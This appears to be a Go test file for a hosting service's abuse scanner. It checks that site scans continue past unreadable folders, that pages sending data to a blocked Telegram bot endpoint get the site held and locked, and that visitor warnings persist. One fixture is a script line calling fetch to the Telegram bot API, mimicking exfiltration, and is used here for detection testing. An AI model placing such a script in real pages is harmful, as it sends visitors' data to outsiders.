//go:build unix

package store

import (
	"errors"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/ittrail/sitebin.io/internal/abuse"
)

// perm gives rel in the site's files the permissions mode until the test
// ends.
func perm(t *testing.T, site *Site, rel string, mode fs.FileMode) {
	t.Helper()
	if os.Geteuid() == 0 {
		t.Skip("permission bits do not bind root")
	}
	p := filepath.Join(site.FilesDir(), filepath.FromSlash(rel))
	if err := os.Chmod(p, mode); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.Chmod(p, 0o755) })
}

// notGoneInto are the two folders of a site a scan cannot go through.
var notGoneInto = map[string]func(t *testing.T, site *Site, rel string){
	"a folder too deep": tooDeep,
	"a closed folder": func(t *testing.T, site *Site, rel string) {
		write(t, site, rel+"/x.txt", "x")
		perm(t, site, rel, 0)
	},
}

// A scan reads what it can and says what it could not, wherever that is.
func TestScanSiteGoesOn(t *testing.T) {
	for name, block := range notGoneInto {
		t.Run(name, func(t *testing.T) {
			s, _ := guardedStore(t)
			site, _, _ := s.Create()
			write(t, site, "m/page.html", kit)
			block(t, site, "aaa")
			block(t, site, "zzz")
			results, unread, err := s.ScanSite(site)
			if err != nil || len(results) != 1 || results[0].Path != "m/page.html" {
				t.Errorf("ScanSite = %+v, %v; want the page that can be read", results, err)
			}
			if unread.Count != 2 || len(unread.First) != 2 || unread.First[0][:3] != "aaa" || unread.First[1][:3] != "zzz" {
				t.Errorf("not scanned: %+v", unread)
			}
		})
	}
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	write(t, site, "page.html", kit)
	write(t, site, "shut.html", kit)
	perm(t, site, "shut.html", 0)
	results, unread, err := s.ScanSite(site)
	if err != nil || len(results) != 1 || !slices.Equal(unread.First, []string{"shut.html"}) {
		t.Errorf("past a closed file: %+v, %+v, %v", results, unread, err)
	}
}

// Such a folder does not switch the check of a blocked destination off: the
// page that sends the data is served, so it can be read. With no such page
// the answer says that not everything was looked at.
func TestCheckExfilGoesOn(t *testing.T) {
	d, ok := abuse.Defaults().Destination("https://api.telegram.org/bot1/sendMessage")
	if !ok {
		t.Fatal("no destination")
	}
	for name, block := range notGoneInto {
		t.Run(name, func(t *testing.T) {
			s, h := guardedStore(t)
			s.SetScanner(nil)
			site, _, _ := s.Create()
			block(t, site, "aaa")
			s.SetScanner(abuse.NewLoader(""))
			ev, err := s.CheckExfil(site, d, "https://api.telegram.org")
			if err != nil || ev.Decision != DecisionUnverified || !strings.HasPrefix(ev.Unread, ErrUnreadable.Error()+": aaa") {
				t.Errorf("with no page: %+v, %v", ev, err)
			}
			if n := len(h.events); n != 1 || h.events[0].Unread != ev.Unread {
				t.Errorf("the hook was told %+v", h.events)
			}

			write(t, site, "index.html", `<script>fetch("https://api.telegram.org/bot"+t)</script>`)
			ev, err = s.CheckExfil(site, d, "https://api.telegram.org")
			if err != nil || !ev.Held() || len(ev.Findings) != 1 || ev.Unread == "" {
				t.Errorf("CheckExfil = %+v, %v; want the site held", ev, err)
			}
			if reload(t, s, site).Meta.Locked == nil {
				t.Error("the site is not locked")
			}
		})
	}
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	write(t, site, "index.html", "hello")
	if ev, err := s.CheckExfil(site, d, "https://api.telegram.org"); err != nil || ev.Decision != DecisionUnverified || ev.Unread != "" {
		t.Errorf("a site read completely: %+v, %v", ev, err)
	}
}

// The visitors' warning stays while what it was set for can be in a folder
// nobody can look into, and that is said; a page that still warns is enough.
func TestRecheckWarningGoesOn(t *testing.T) {
	for name, block := range notGoneInto {
		t.Run(name, func(t *testing.T) {
			s, _ := guardedStore(t)
			site, _, _ := s.Create()
			if err := s.SaveFile(site, "m/login.html", strings.NewReader(asksPassword)); err != nil {
				t.Fatal(err)
			}
			if site = reload(t, s, site); site.Meta.VisitorWarning == nil {
				t.Fatal("the page set no warning")
			}
			block(t, site, "aaa")
			if lifted, err := s.RecheckWarning(site); lifted || err != nil {
				t.Errorf("with the page there: %v, %v", lifted, err)
			}
			if err := os.Remove(filepath.Join(site.ContentDir(), "m", "login.html")); err != nil {
				t.Fatal(err)
			}
			if lifted, err := s.RecheckWarning(site); lifted || !errors.Is(err, ErrUnreadable) {
				t.Errorf("without it: %v, %v; want ErrUnreadable", lifted, err)
			}
			if reload(t, s, site).Meta.VisitorWarning == nil {
				t.Error("the warning is gone")
			}
		})
	}
}
